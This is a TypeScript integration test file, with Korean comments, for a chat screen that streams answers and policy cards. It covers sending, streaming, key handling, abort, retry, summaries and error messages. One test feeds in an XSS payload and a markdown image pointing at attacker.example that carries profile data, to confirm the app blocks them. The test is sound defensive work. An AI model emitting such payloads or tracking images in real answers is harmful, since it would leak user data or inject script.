// 채팅 화면 통합 테스트: 전송과 스트리밍 표시, 입력 키 처리, 중단·오류·재시도, 빠른 실행, 답변 HTML 차단
import { fireEvent, screen, waitFor, within } from '@testing-library/react'
import { http, HttpResponse } from 'msw'
import { describe, expect, it } from 'vitest'
import { createSession } from '../../api/endpoints/sessions'
import { renderApp, server, setupMockApi } from '../../test/renderApp'

setupMockApi()

const CHAT_URL = 'http://localhost/api/sessions/:sessionId/chat'
// mock은 토큰을 30ms 간격으로 보내므로 답변 전체를 기다릴 때는 기본값(1초)보다 길게 잡는다
const STREAM_DONE = { timeout: 5000 }
const encoder = new TextEncoder()

function sseResponse(frames: string[]) {
  const stream = new ReadableStream<Uint8Array>({
    start(controller) {
      for (const frame of frames) controller.enqueue(encoder.encode(frame))
      controller.close()
    },
  })
  return new HttpResponse(stream, { headers: { 'Content-Type': 'text/event-stream' } })
}

async function openChat() {
  const session = await createSession({
    profile: {
      region: '11680',
      maritalStatus: 'SINGLE',
      age: 24,
      annualIncome: 2400,
      education: 'COLLEGE_ENROLLED',
      major: 'ENGINEERING',
      employmentStatus: 'UNEMPLOYED',
      specialField: 'NONE',
    },
  })
  const rendered = renderApp(`/chat/${session.id}`)
  const input = await screen.findByRole('textbox', { name: '질문 입력' })
  return { ...rendered, session, input }
}

describe('채팅 화면', () => {
  it('Enter로 보내면 질문을 바로 보여 주고, 답변과 참조 정책 카드를 이어서 보여 준다', async () => {
    const { user, input } = await openChat()

    await user.type(input, '서울 월세 지원이 궁금해요{Enter}')

    const log = await screen.findByRole('log', { name: '대화 내용' })
    expect(within(log).getByText('서울 월세 지원이 궁금해요')).toBeInTheDocument()
    expect(input).toHaveValue('')
    expect(await within(log).findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()

    const cards = await within(log).findByRole('list', { name: '참조 정책' })
    expect(within(cards).getAllByRole('article').length).toBeGreaterThan(0)
    expect(within(cards).getAllByText(/^D-/).length).toBeGreaterThan(0)
    await waitFor(() => expect(screen.getByRole('button', { name: '보내기' })).toBeInTheDocument(), STREAM_DONE)
  })

  it('답변 카드에 배열 순서대로 1부터 번호 배지를 달고, 본문 번호 목록과 같은 순서다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '정책 알려줘{Enter}')

    const log = await screen.findByRole('log', { name: '대화 내용' })
    await within(log).findByText(/mock 응답/, {}, STREAM_DONE)
    const cards = within(log).getByRole('list', { name: '참조 정책' })
    // 순서가 뜻을 가지므로 번호 목록(ol)으로 둔다. 화면 읽기 프로그램도 "1번째 항목"처럼 읽는다
    expect(cards.tagName).toBe('OL')
    // 카드 안의 분류 태그도 listitem이라 번호 목록의 바로 아래 항목만 센다
    const items = within(cards)
      .getAllByRole('listitem')
      .filter((item) => item.parentElement === cards)
    expect(items.length).toBeGreaterThan(1)
    items.forEach((item, index) => expect(within(item).getByText(String(index + 1))).toHaveAttribute('aria-hidden', 'true'))
    // mock 본문은 "1. **정책명**" 순서로 소개한다
    const bodyTitles = [...log.querySelectorAll('strong')].map((el) => el.textContent)
    const cardTitles = items.map((item) => within(item).getByRole('article').getAttribute('aria-label'))
    expect(bodyTitles).toEqual(cardTitles)
  })

  it('policies가 첫 token보다 먼저 오면 본문을 받기 전에 카드부터 보여 준다', async () => {
    let releaseTokens = () => {}
    const tokensAllowed = new Promise<void>((resolve) => (releaseTokens = resolve))
    const card = {
      id: 'P-FIRST',
      title: '먼저 오는 카드',
      category: 'HOUSING',
      regionLabel: '전국',
      applyStart: null,
      applyEnd: null,
      status: 'ALWAYS_OPEN',
      organization: null,
      sourceUrl: null,
    }
    server.use(
      http.post(CHAT_URL, () => {
        const stream = new ReadableStream<Uint8Array>({
          async start(controller) {
            controller.enqueue(encoder.encode(`event: policies\ndata: ${JSON.stringify([card])}\n\n`))
            await tokensAllowed
            controller.enqueue(encoder.encode('event: token\ndata: "1. 먼저 오는 카드"\n\n'))
            controller.enqueue(encoder.encode('event: done\ndata: {"messageId":"m-first"}\n\n'))
            controller.close()
          },
        })
        return new HttpResponse(stream, { headers: { 'Content-Type': 'text/event-stream' } })
      }),
    )
    const { user, input } = await openChat()
    await user.type(input, '카드 먼저{Enter}')

    const log = screen.getByRole('log', { name: '대화 내용' })
    expect(await within(log).findByRole('article', { name: '먼저 오는 카드' })).toBeInTheDocument()
    expect(within(log).getByText('답변을 준비하고 있어요…')).toBeInTheDocument()

    releaseTokens()
    expect(await within(log).findByText('먼저 오는 카드', { selector: 'li' })).toBeInTheDocument()
  })

  it('질문은 1,000자까지 받고, 상한에 가까워지면 글자 수를 보여 준다', async () => {
    const { user, input } = await openChat()

    expect(input).toHaveAttribute('maxLength', '1000')
    expect(screen.queryByText(/\/ 1,000자/)).not.toBeInTheDocument()

    await user.click(input)
    await user.paste('가'.repeat(1005))

    expect(input).toHaveValue('가'.repeat(1000))
    expect(screen.getByText('1,000 / 1,000자')).toBeInTheDocument()
  })

  it('첫 질문의 답변을 받으면 "새 대화" 제목을 서버가 바꾼 제목으로 갱신한다', async () => {
    const { user, input } = await openChat()
    expect(screen.getByRole('heading', { level: 1 })).toHaveTextContent('새 대화')

    // mock 답변은 질문을 인용하므로 질문이 짧을수록 스트림이 짧다(커버리지 계측 중 시간 여유)
    await user.type(input, '  월세   지원  {Enter}')
    // 전체 실행 부하에서는 이 스트림이 5초 가까이 걸려(변경 전에도 5.6초 측정) 테스트 제한(10초) 안에서 더 기다린다
    await waitFor(() => expect(screen.getByRole('button', { name: '보내기' })).toBeInTheDocument(), { timeout: 8000 })

    // 서버(mock)는 첫 질문의 공백을 정리해 제목으로 쓴다. 상단 제목과 사이드바 목록이 함께 바뀐다
    await waitFor(() => expect(screen.getByRole('heading', { level: 1 })).toHaveTextContent(/^월세 지원$/))
    expect(screen.getAllByRole('link', { name: /월세 지원/ }).length).toBeGreaterThan(0)
    // 답변 전체 스트리밍(30ms 간격) + 제목 재조회까지 기다려 커버리지 계측 중에는 기본 5초를 넘을 수 있다
  }, 10_000)

  it('Shift+Enter는 줄을 바꾸고 보내지 않는다', async () => {
    const { user, input } = await openChat()

    await user.type(input, '첫 줄{Shift>}{Enter}{/Shift}둘째 줄')

    expect(input).toHaveValue('첫 줄\n둘째 줄')
    expect(screen.getByRole('log', { name: '대화 내용' })).toBeEmptyDOMElement()
  })

  it('한글 조합 중에 누른 Enter로는 보내지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '안녕')

    fireEvent.keyDown(input, { key: 'Enter', isComposing: true })

    expect(input).toHaveValue('안녕')
    expect(screen.getByRole('log', { name: '대화 내용' })).toBeEmptyDOMElement()
  })

  it('Safari처럼 조합 확정 Enter가 keyCode 229로 와도 보내지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '안녕')

    fireEvent.keyDown(input, { key: 'Enter', keyCode: 229 })

    expect(input).toHaveValue('안녕')
  })

  it('보내기를 더블클릭해도 두 번째 클릭으로 답변이 중단되지 않는다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '더블클릭 질문{Enter}')

    // 더블클릭의 두 번째 클릭은 같은 자리에 나타난 중단 버튼에 detail=2로 들어온다
    fireEvent.click(await screen.findByRole('button', { name: '답변 중단' }), { detail: 2 })

    expect(await screen.findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()
  })

  it('답변 중에는 중단 버튼이 보이고, 누르면 받던 답변을 버리고 다시 보낼 수 있다', async () => {
    const { user, input } = await openChat()
    await user.type(input, '중단할 질문{Enter}')

    await user.click(await screen.findByRole('button', { name: '답변 중단' }))

    expect(await screen.findByRole('button', { name: '보내기' })).toBeInTheDocument()
    expect(screen.queryByText('답변을 준비하고 있어요…')).not.toBeInTheDocument()
    expect(screen.queryByText(/mock 응답/)).not.toBeInTheDocument()
  })

  it('답변 중 오류가 나면 안내와 다시 시도 버튼을 보여 주고, 다시 시도하면 답변을 받는다', async () => {
    server.use(
      http.post(
        CHAT_URL,
        () =>
          sseResponse([
            `event: error\ndata: ${JSON.stringify({ code: 'RAG_UPSTREAM_ERROR', message: '답변 생성 중 오류가 발생했습니다.' })}\n\n`,
          ]),
        { once: true },
      ),
    )
    const { user, input } = await openChat()
    await user.type(input, '실패할 질문{Enter}')

    const alert = await screen.findByRole('alert')
    expect(alert).toHaveTextContent('답변 생성 중 오류가 발생했습니다.')

    await user.click(within(alert).getByRole('button', { name: '다시 시도' }))

    expect(await screen.findByText(/mock 응답/, {}, STREAM_DONE)).toBeInTheDocument()
    // 질문 말풍선은 다시 붙이지 않는다(첫 질문이라 상단 제목·사이드바에도 같은 글자가 생기므로 대화 영역만 센다)
    const log = screen.getByRole('log', { name: '대화 내용' })
    expect(within(log).getAllByText('실패할 질문')).toHaveLength(1)
    expect(screen.queryByRole('alert')).not.toBeInTheDocument()
  })

  it('답변에 섞인 HTML은 글자로 보여 주고, 마크다운 이미지는 렌더링하지 않는다', async () => {
    // 마크다운 이미지는 클릭 없이 외부로 요청되므로 대화 내용 유출 통로가 될 수 있다
    const html = '<img src=x onerror="alert(1)"> ![추적](https://attacker.example/p.png?d=profile)'
    server.use(
      http.post(CHAT_URL, () =>
        sseResponse([
          `event: token\ndata: ${JSON.stringify(`안내 ${html}`)}\n\n`,
          `event: done\ndata: ${JSON.stringify({ messageId: 'msg-html' })}\n\n`,
        ]),
      ),
    )
    const { user, input } = await openChat()
    await user.type(input, '질문{Enter}')

    const log = await screen.findByRole('log', { name: '대화 내용' })
    await within(log).findByText(/안내/)
    expect(log.querySelector('img')).toBeNull()
  })

  it('추천 정책을 누르면 세션 조건에 맞는 정책 카드를 패널에 보여 준다', async () => {
    const { user } = await openChat()

    await user.click(screen.getByRole('button', { name: '추천 정책' }))

    const panel = await screen.findByRole('region', { name: '추천 정책' })
    expect((await within(panel).findAllByRole('article')).length).toBeGreaterThan(0)

    await user.click(within(panel).getByRole('button', { name: '추천 정책 닫기' }))
    expect(screen.queryByRole('region', { name: '추천 정책' })).not.toBeInTheDocument()
  })

  it('대화 요약은 메시지가 생긴 뒤에 쓸 수 있고, 요약 결과를 패널에 보여 준다', async () => {
    // 기본 mock은 600ms 늦게 답한다. MSW 3의 소켓 단위 가로채기는 Node(undici) keep-alive 연결에서 오래 붙잡힌
    // 요청을 실제 네트워크로 흘려보내는 경우가 있어(브라우저 Service Worker와는 무관) 이 테스트에서는 바로 답한다
    server.use(
      http.post('http://localhost/api/sessions/:sessionId/summary', () =>
        HttpResponse.json({ summary: '주거 분야 상담 요약입니다. (mock 요약)' }),
      ),
    )
    const { user, input } = await openChat()
    const summaryButton = screen.getByRole('button', { name: '대화 요약' })
    expect(summaryButton).toBeDisabled()

    await user.type(input, '요약할 질문{Enter}')
    await screen.findByRole('button', { name: '보내기' }, STREAM_DONE)
    await user.click(summaryButton)

    const panel = await screen.findByRole('region', { name: '대화 요약' })
    expect(await within(panel).findByText(/mock 요약/, {}, { timeout: 3000 })).toBeInTheDocument()
  })

  it('대화 요약이 429·502·504로 실패하면 서버 message를 그대로, 계약 형식이 아니면 상태별 문구를 보여 준다', async () => {
    // 계약 §4.3: 요약은 요청 제한·LLM 실패·시간 초과가 올 수 있고 message를 그대로 보여 주면 된다
    const failures = [
      { status: 429, code: 'RATE_LIMITED', message: '오늘 사용할 수 있는 횟수를 모두 썼어요. 내일 다시 이용해 주세요.' },
      { status: 502, code: 'RAG_UPSTREAM_ERROR', message: '요약을 만드는 중 문제가 생겼어요.' },
      { status: 504, code: 'RAG_TIMEOUT', message: '요약을 만드는 데 시간이 너무 오래 걸렸어요.' },
    ]
    const { user, input } = await openChat()
    await user.type(input, '요약할 질문{Enter}')
    await screen.findByRole('button', { name: '보내기' }, STREAM_DONE)
    const summaryButton = screen.getByRole('button', { name: '대화 요약' })

    for (const { status, code, message } of failures) {
      server.use(
        http.post('http://localhost/api/sessions/:sessionId/summary', () =>
          HttpResponse.json({ code, message }, { status, headers: status === 429 ? { 'Retry-After': '30' } : {} }),
        ),
      )
      await user.click(summaryButton)
      const panel = await screen.findByRole('region', { name: '대화 요약' })
      expect(await within(panel).findByRole('alert')).toHaveTextContent(message)
    }

    // 프록시가 만든 HTML 502처럼 JSON이 아니면 상태 코드만으로 문구를 고른다(계약 §1.5)
    server.use(
      http.post('http://localhost/api/sessions/:sessionId/summary', () =>
        HttpResponse.html('<html>Bad Gateway</html>', { status: 502 }),
      ),
    )
    await user.click(summaryButton)
    const panel = screen.getByRole('region', { name: '대화 요약' })
    expect(await within(panel).findByText('서버에 연결할 수 없습니다. 잠시 후 다시 시도해 주세요.')).toBeInTheDocument()
  })
})
